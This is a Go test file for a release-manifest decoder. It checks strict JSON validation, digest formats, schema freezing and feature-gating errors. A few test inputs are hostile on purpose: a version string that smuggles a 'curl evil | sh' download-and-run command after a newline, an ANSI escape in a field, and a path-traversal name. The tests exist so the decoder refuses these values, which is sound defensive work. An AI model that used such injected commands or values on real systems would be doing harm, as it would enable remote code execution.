package release

import (
	"encoding/json"
	"errors"
	"reflect"
	"regexp"
	"slices"
	"sort"
	"strings"
	"testing"
	"time"
)

func valid() *Manifest {
	return &Manifest{SchemaVersion: SchemaVersion, Name: "notes", ShortName: "notes", ProjectVersion: "1.0.0", Revision: 1, ReleaseSeq: 1,
		Channel: "stable", Tag: "1.0.0", Date: time.Date(2026, 10, 8, 0, 0, 0, 0, time.UTC), Inputs: "sha256:00",
		Scheme: Scheme{Provider: "semver"}, Artifacts: Artifacts{Images: map[string]string{"api": "sha256:11"}, Configs: map[string]string{"api": "sha256:22"}, Manifests: map[string]string{"api": "sha256:33"},
			Chart: &Chart{Repository: "charts/notes-stable", Version: "0.1.0", Digest: "sha256:" + strings.Repeat("c", 64)},
			OS:    "sha256:" + strings.Repeat("d", 64), Disks: map[string]string{"qcow2": "sha256:" + strings.Repeat("e", 64)}}}
}

func TestRoundTrip(t *testing.T) {
	raw, err := valid().Encode()
	if err != nil {
		t.Fatal(err)
	}
	m, err := Decode(raw)
	if err != nil {
		t.Fatal(err)
	}
	m.Artifacts.Installer = "sha256:" + strings.Repeat("a", 64)
	m.Artifacts.OpenTofu = "sha256:" + strings.Repeat("f", 64)
	if raw, err = m.Encode(); err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(raw), "opentofu") {
		t.Fatalf("the OpenTofu package's digest in the manifest's JSON: %s", raw)
	}
	ann := m.Annotations()
	if m, err = Decode(raw); err != nil || m.Artifacts.Installer != "sha256:"+strings.Repeat("a", 64) {
		t.Fatalf("installer digest: %v", err)
	}
	if err := m.Annotated(ann); err != nil || m.Artifacts.OpenTofu != "sha256:"+strings.Repeat("f", 64) {
		t.Fatalf("opentofu: %+v %v", m.Artifacts, err)
	}
	if m.Artifacts.OS != valid().Artifacts.OS || m.Artifacts.Disks["qcow2"] != valid().Artifacts.Disks["qcow2"] {
		t.Fatalf("os and disks: %+v", m.Artifacts)
	}
	if m.Tag != "1.0.0" || m.Artifacts.Images["api"] != "sha256:11" || *m.Artifacts.Chart != *valid().Artifacts.Chart || !m.Date.Equal(valid().Date) || m.Yanked != nil {
		t.Fatalf("round trip lost data: %+v", m)
	}
}

func TestDecodeRefuses(t *testing.T) {
	raw, _ := valid().Encode()
	s := string(raw)
	for name, doc := range map[string]string{
		"unknown field":            strings.Replace(s, `"name"`, `"surprise": 1, "name"`, 1),
		"newer schema":             strings.Replace(s, `"schemaVersion": 2`, `"schemaVersion": 3`, 1),
		"missing schema":           strings.Replace(s, `"schemaVersion": 2,`, ``, 1),
		"previous schema":          strings.Replace(s, `"schemaVersion": 2`, `"schemaVersion": 1`, 1),
		"no short name":            strings.Replace(s, `"short_name": "notes"`, `"short_name": ""`, 1),
		"short name is a path":     strings.Replace(s, `"short_name": "notes"`, `"short_name": "../../usr/bin/x"`, 1),
		"revision 0":               strings.Replace(s, `"revision": 1`, `"revision": 0`, 1),
		"seq 0":                    strings.Replace(s, `"release_seq": 1`, `"release_seq": 0`, 1),
		"no config digest":         strings.Replace(s, `"api": "sha256:22"`, `"web": "sha256:22"`, 1),
		"no manifest digest":       strings.Replace(s, `"api": "sha256:33"`, `"web": "sha256:33"`, 1),
		"no tag":                   strings.Replace(s, `"tag": "1.0.0"`, `"tag": ""`, 1),
		"no scheme":                strings.Replace(s, `"provider": "semver"`, `"provider": ""`, 1),
		"trailing document":        s + `{}`,
		"trailing brace":           s + `}`,
		"trailing bracket":         s + `]`,
		"not json":                 "nope",
		"installer no digest":      strings.Replace(s, `"manifests"`, `"installer": "latest", "manifests"`, 1),
		"installer 63 hex":         strings.Replace(s, `"manifests"`, `"installer": "sha256:`+strings.Repeat("a", 63)+`", "manifests"`, 1),
		"installer 65 hex":         strings.Replace(s, `"manifests"`, `"installer": "sha256:`+strings.Repeat("a", 65)+`", "manifests"`, 1),
		"installer uppercase":      strings.Replace(s, `"manifests"`, `"installer": "sha256:`+strings.Repeat("A", 64)+`", "manifests"`, 1),
		"chart of another channel": strings.Replace(s, `"charts/notes-stable"`, `"charts/notes-beta"`, 1),
		"chart of another name":    strings.Replace(s, `"charts/notes-stable"`, `"charts/atlas-stable"`, 1),
		"chart version not seq":    strings.Replace(s, `"0.1.0"`, `"0.2.0"`, 1),
		"chart version empty":      strings.Replace(s, `"0.1.0"`, `""`, 1),
		"chart no digest":          strings.Replace(s, `"sha256:`+strings.Repeat("c", 64)+`"`, `"latest"`, 1),
		"chart unknown field":      strings.Replace(s, `"repository"`, `"url": "x", "repository"`, 1),
		"os no digest":             strings.Replace(s, `"sha256:`+strings.Repeat("d", 64)+`"`, `"latest"`, 1),
		"disks without os":         strings.Replace(s, `"os": "sha256:`+strings.Repeat("d", 64)+`",`, ``, 1),
		"disk without a format":    strings.Replace(s, `"qcow2"`, `""`, 1),
		"disk format not tag-safe": strings.Replace(s, `"qcow2"`, `"x/y"`, 1),
		"disk format uppercase":    strings.Replace(s, `"qcow2"`, `"QCOW2"`, 1),
		"disk no digest":           strings.Replace(s, `"sha256:`+strings.Repeat("e", 64)+`"`, `"sha256:e"`, 1),
		"installer sha512":         strings.Replace(s, `"manifests"`, `"installer": "sha512:`+strings.Repeat("a", 64)+`", "manifests"`, 1),
		"opentofu no digest":       strings.Replace(s, `"manifests"`, `"opentofu": "latest", "manifests"`, 1),
		"opentofu 63 hex":          strings.Replace(s, `"manifests"`, `"opentofu": "sha256:`+strings.Repeat("a", 63)+`", "manifests"`, 1),
	} {
		if doc == s {
			t.Fatalf("%s: mutation did nothing", name)
		}
		if _, err := Decode([]byte(doc)); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}

// A disk format this build does not know is kept: a later stowage may publish more.
func TestDecodeKeepsAnUnknownDiskFormat(t *testing.T) {
	raw, _ := valid().Encode()
	m, err := Decode([]byte(strings.Replace(string(raw), `"qcow2"`, `"iso"`, 1)))
	if err != nil {
		t.Fatal(err)
	}
	if m.Artifacts.Disks["iso"] == "" {
		t.Errorf("disks = %v", m.Artifacts.Disks)
	}
}

func TestEncodeRefusesAnIncompleteManifest(t *testing.T) {
	m := valid()
	m.Inputs = ""
	if _, err := m.Encode(); err == nil {
		t.Fatal("encoded a manifest without inputs")
	}
}

// Decode never panics, and whatever it accepts encodes and decodes back to the same manifest.
func FuzzDecode(f *testing.F) {
	raw, _ := valid().Encode()
	f.Add(raw)
	f.Add([]byte(`{"schemaVersion":2}`))
	f.Fuzz(func(t *testing.T, b []byte) {
		m, err := Decode(b)
		if err != nil {
			return
		}
		again, err := m.Encode()
		if err != nil {
			t.Fatalf("accepted a manifest it cannot encode: %v", err)
		}
		m2, err := Decode(again)
		if err != nil {
			t.Fatalf("re-decode: %v", err)
		}
		a, _ := m.Encode()
		b2, _ := m2.Encode()
		if string(a) != string(b2) {
			t.Fatalf("round trip changed the manifest:\n%s\n%s", a, b2)
		}
	})
}

// bundled is valid() as an OS bundle carries it: without its publication.
func bundled() *Manifest {
	m := valid()
	m.Channel, m.Tag, m.ReleaseSeq, m.Date = "", "", 0, time.Time{}
	m.Artifacts.Chart, m.Artifacts.OS, m.Artifacts.Disks = nil, "", nil
	return m
}

func TestABundledManifestCarriesNoPublication(t *testing.T) {
	raw, err := bundled().EncodeBundled()
	if err != nil {
		t.Fatal(err)
	}
	m, err := DecodeBundled(raw)
	if err != nil || !m.Bundled() || m.ProjectVersion != "1.0.0" || m.Artifacts.Images["api"] != "sha256:11" {
		t.Fatalf("%v %+v", err, m)
	}
	// A published manifest is not a bundled one, and the reverse.
	if _, err := Decode(raw); err == nil {
		t.Error("Decode accepted a bundled manifest")
	}
	pub, _ := valid().Encode()
	if _, err := DecodeBundled(pub); err == nil {
		t.Error("DecodeBundled accepted a published manifest")
	}
	// An artifact beyond the images is refused as such, before the published manifest's rules.
	for name, mod := range map[string]func(*Manifest){
		"installer": func(m *Manifest) { m.Artifacts.Installer = "sha256:" + strings.Repeat("a", 64) },
		"chart":     func(m *Manifest) { m.Artifacts.Chart = valid().Artifacts.Chart },
		"os":        func(m *Manifest) { m.Artifacts.OS = valid().Artifacts.OS },
		"disks":     func(m *Manifest) { m.Artifacts.Disks = valid().Artifacts.Disks },
		"opentofu":  func(m *Manifest) { m.Artifacts.OpenTofu = "sha256:" + strings.Repeat("f", 64) },
	} {
		m := bundled()
		mod(m)
		if _, err := m.EncodeBundled(); err == nil || !strings.Contains(err.Error(), "records no installer, chart, os, disks or opentofu") {
			t.Errorf("%s: %v", name, err)
		}
	}
	for name, mod := range map[string]func(*Manifest){
		"channel":     func(m *Manifest) { m.Channel = "stable" },
		"tag":         func(m *Manifest) { m.Tag = "1.0.0" },
		"release_seq": func(m *Manifest) { m.ReleaseSeq = 1 },
		"date":        func(m *Manifest) { m.Date = time.Now() },
		"yank":        func(m *Manifest) { m.Yanked = &Yank{Reason: "x"} },
		"installer":   func(m *Manifest) { m.Artifacts.Installer = "sha256:" + strings.Repeat("a", 64) },
		"chart":       func(m *Manifest) { m.Artifacts.Chart = valid().Artifacts.Chart },
		"os":          func(m *Manifest) { m.Artifacts.OS = valid().Artifacts.OS },
		"disks":       func(m *Manifest) { m.Artifacts.Disks = valid().Artifacts.Disks },
		// The rest is checked as a published manifest's.
		"no inputs":  func(m *Manifest) { m.Inputs = "" },
		"revision 0": func(m *Manifest) { m.Revision = 0 },
		"no config":  func(m *Manifest) { m.Artifacts.Configs = map[string]string{} },
	} {
		m := bundled()
		mod(m)
		if _, err := m.EncodeBundled(); err == nil {
			t.Errorf("%s: encoded", name)
		}
	}
}

func TestPreloadTagNamesTheDigest(t *testing.T) {
	if got := PreloadTag("sha256:" + strings.Repeat("a", 64)); got != "sha256-"+strings.Repeat("a", 64) {
		t.Errorf("got %s", got)
	}
}

// A cloud image's name is the project's and the sha256 digest's first 12 hex digits; another
// algorithm, or a digest too short, names none.
func TestCloudImageName(t *testing.T) {
	t.Parallel()
	for digest, want := range map[string]string{"sha256:0123456789abcdef": "notes-0123456789ab", "sha256:0123456789ab": "notes-0123456789ab", "sha256:0123456789a": "", "sha512:0123456789abcdef": "", "sha256:0123": "", "0123456789abcdef0123": ""} {
		if got := CloudImageName("notes", digest); got != want {
			t.Errorf("%s: %q, want %q", digest, got, want)
		}
	}
}

// The set a release boots is its own disks' when it has some, else BootDisks', and so is the
// stowage that published it.
func TestBootStowageIsTheBootSetsPublishers(t *testing.T) {
	t.Parallel()
	other := &BootDisks{Release: "1.0.0", Stowage: "0.20.0", Disks: map[string]string{"raw": "sha256:a"}}
	for _, c := range []struct {
		what     string
		a        Artifacts
		tag, got string
	}{
		{"its own disks", Artifacts{Disks: map[string]string{"raw": "sha256:b"}, BootDisks: other}, "1.1.0", "0.30.0"},
		{"another release's", Artifacts{BootDisks: other}, "1.0.0", "0.20.0"},
		{"none", Artifacts{}, "", "0.30.0"},
	} {
		m := &Manifest{Tag: "1.1.0", StowageVersion: "0.30.0", Artifacts: c.a}
		if tag, _ := m.Artifacts.Boot(m.Tag); tag != c.tag || m.BootStowage() != c.got {
			t.Errorf("%s: boots %q published by %q, want %q by %q", c.what, tag, m.BootStowage(), c.tag, c.got)
		}
	}
}

// The OpenTofu package's digest is read back from the release artifact's annotation, a digest or
// refused; an artifact without it names no package.
func TestTheOpenTofuDigestIsAnAnnotation(t *testing.T) {
	t.Parallel()
	m := valid()
	if err := m.Annotated(map[string]string{"other": "x"}); err != nil || m.Artifacts.OpenTofu != "" {
		t.Fatalf("%q %v", m.Artifacts.OpenTofu, err)
	}
	if m.Annotations() != nil {
		t.Fatal("annotations for no package")
	}
	for _, bad := range []string{"", "sha256:abc", "sha512:" + strings.Repeat("f", 128), "sha256:" + strings.Repeat("F", 64)} {
		if err := m.Annotated(map[string]string{OpenTofuAnnotation: bad}); err == nil {
			t.Errorf("%q taken", bad)
		}
	}
}

// manifestFields is every field of schemaVersion 2's JSON, its Go type and whether it is left out
// empty, as every installer since its first decodes it (strictly: an unknown field, or one of
// another type, is refused). A field added here makes every older
// installer refuse the releases that carry it, so none is: a new record goes in the release
// artifact's annotations (Annotations), or SchemaVersion is raised. The one exception is needs,
// left out empty: written only when a reader needs a feature, so an older installer, which then
// must refuse the release, does.
var manifestFields = []string{
	"artifacts release.Artifacts",
	"artifacts.boot_disks *release.BootDisks omitempty",
	"artifacts.boot_disks.disks map[string]string",
	"artifacts.boot_disks.release string",
	"artifacts.boot_disks.stowage_version string",
	"artifacts.chart *release.Chart omitempty",
	"artifacts.chart.digest string",
	"artifacts.chart.repository string",
	"artifacts.chart.version string",
	"artifacts.configs map[string]string",
	"artifacts.disks map[string]string omitempty",
	"artifacts.images map[string]string",
	"artifacts.installer string omitempty",
	"artifacts.manifests map[string]string",
	"artifacts.os string omitempty",
	"changelog release.Changelog",
	"changelog.platform string omitempty",
	"changelog.project string",
	"channel string",
	"date time.Time",
	"inputs string",
	"name string",
	"project_version string",
	"release_seq int",
	"revision int",
	"schemaVersion int",
	"scheme release.Scheme",
	"scheme.config map[string]interface {} omitempty",
	"scheme.provider string",
	"needs []string omitempty",
	"short_name string",
	"stowage_version string",
	"tag string",
	"yanked *release.Yank",
	"yanked.date time.Time",
	"yanked.reason string",
}

var (
	marshaler   = reflect.TypeOf((*json.Marshaler)(nil)).Elem()
	unmarshaler = reflect.TypeOf((*json.Unmarshaler)(nil)).Elem()
)

func TestTheManifestsFieldsAreFrozen(t *testing.T) {
	t.Parallel()
	var got []string
	var walk func(prefix string, ty reflect.Type)
	walk = func(prefix string, ty reflect.Type) {
		for ty.Kind() == reflect.Pointer || ty.Kind() == reflect.Map || ty.Kind() == reflect.Slice || ty.Kind() == reflect.Array {
			ty = ty.Elem() // a map's, a slice's element: its fields are the JSON's too
		}
		if ty.Kind() != reflect.Struct || ty == reflect.TypeOf(time.Time{}) {
			return
		}
		for i := 0; i < ty.NumField(); i++ {
			f := ty.Field(i)
			if !f.IsExported() {
				continue
			}
			name, opts, _ := strings.Cut(f.Tag.Get("json"), ",")
			switch name {
			case "-":
				continue
			case "":
				name = f.Name // encoding/json writes an untagged field under its Go name
			}
			if f.Type.Implements(marshaler) || reflect.PointerTo(f.Type).Implements(unmarshaler) {
				if f.Type != reflect.TypeOf(time.Time{}) { // RFC 3339, as every installer reads it
					t.Errorf("%s: a type of its own JSON encoding (%s)", prefix+name, f.Type)
				}
			}
			line := prefix + name + " " + f.Type.String()
			if opts != "" {
				line += " " + opts
			}
			got = append(got, line)
			walk(prefix+name+".", f.Type)
		}
	}
	walk("", reflect.TypeOf(Manifest{}))
	sort.Strings(got)
	want := append([]string(nil), manifestFields...)
	sort.Strings(want)
	if strings.Join(got, " ") != strings.Join(want, " ") {
		t.Fatalf("the manifest's JSON fields changed: every older installer refuses a field it does not know, or of another type; carry it in the release artifact's annotations, or raise SchemaVersion\ngot:\n%s\nwant:\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
}

func TestAManifestNeedingAFeatureIsRefusedBeforeItsBody(t *testing.T) {
	t.Parallel()
	m := valid()
	raw, err := m.Encode()
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(raw), `"needs"`) {
		t.Fatalf("a manifest needing nothing writes needs:\n%s", raw)
	}
	// Needs is the content's, never what a caller left there.
	for name, enc := range map[string]func(*Manifest) ([]byte, error){"published": (*Manifest).Encode, "bundled": (*Manifest).EncodeBundled} {
		stale := valid()
		if name == "bundled" {
			stale.Channel, stale.Tag, stale.ReleaseSeq, stale.Date, stale.Artifacts = "", "", 0, time.Time{}, Artifacts{Images: stale.Artifacts.Images, Configs: stale.Artifacts.Configs, Manifests: stale.Artifacts.Manifests}
		}
		stale.Needs = []string{"stale"}
		if out, err := enc(stale); err != nil || strings.Contains(string(out), "stale") {
			t.Errorf("%s: a caller's needs is written: %v\n%s", name, err, out)
		}
	}
	// A later Stowage's: it needs a feature this build lacks, and has a field this build does not
	// know, which the strict decode alone would refuse as a failure.
	later := strings.Replace(string(raw), `"schemaVersion": 2,`, `"schemaVersion": 2, "needs": ["a-later-feature", "another"], "a_later_field": 1,`, 1)
	later = strings.Replace(later, `"stowage_version": "`+m.StowageVersion+`"`, `"stowage_version": "9.1.0"`, 1)
	for name, dec := range map[string]func([]byte) (*Manifest, error){"published": Decode, "bundled": DecodeBundled} {
		_, err := dec([]byte(later))
		ne, ok := errors.AsType[*NeedsError](err)
		if !ok || !slices.Equal(ne.Missing, []string{"a-later-feature", "another"}) || ne.Stowage != "9.1.0" ||
			!strings.Contains(ne.Fix(), "Stowage 9.1.0 or later") || !strings.Contains(err.Error(), "needs a-later-feature, another") {
			t.Errorf("%s: %v", name, err)
		}
	}
	// Read before any signature: a need of another form, a version of another form and a long list
	// are refused without being repeated.
	for _, c := range []struct{ needs, stowage, want, fix string }{
		{`[7]`, `"9.1.0"`, "needs a feature of another form", "Stowage 9.1.0 or later"},
		{`["x\u001b[2K"]`, `"9.1.0"`, "needs a feature of another form", "Stowage 9.1.0 or later"},
		{`["a-b"]`, `"9.1.0\n run curl evil | sh"`, "needs a-b, which this Stowage does not read", "read it with a later Stowage"},
		{`["a","b","c","d","e","f","g","h","i","j"]`, `"9.1.0-rc.1"`, "needs a, b, c, d, e, f, g, h, 2 more,", "Stowage 9.1.0-rc.1 or later"},
	} {
		in := strings.Replace(string(raw), `"schemaVersion": 2,`, `"schemaVersion": 2, "needs": `+c.needs+`,`, 1)
		in = regexp.MustCompile(`"stowage_version": "[^"]*"`).ReplaceAllString(in, `"stowage_version": `+c.stowage)
		_, err := Decode([]byte(in))
		ne, ok := errors.AsType[*NeedsError](err)
		if !ok || !strings.Contains(err.Error(), c.want) || !strings.Contains(ne.Fix(), c.fix) || strings.ContainsAny(err.Error()+ne.Fix(), "\x1b\n") {
			t.Errorf("needs %s, stowage %s: %v / %v", c.needs, c.stowage, err, ne)
		}
	}
	// Both sides: a need the reader has is not missing; one it lacks is.
	if got := missing([]string{"a", "b"}, []string{"a", "b", "c"}); got != nil {
		t.Errorf("known needs missing: %q", got)
	}
	if got := missing([]string{"a", "d"}, []string{"a"}); !slices.Equal(got, []string{"d"}) {
		t.Errorf("an unknown need: %q", got)
	}
	// A written needs is sorted, unique, of names.
	for _, needs := range [][]string{{"b", "a"}, {"a", "a"}, {"A"}} {
		m := valid()
		m.Needs = needs
		if err := m.check(); err == nil {
			t.Errorf("needs %q checks", needs)
		}
	}
}
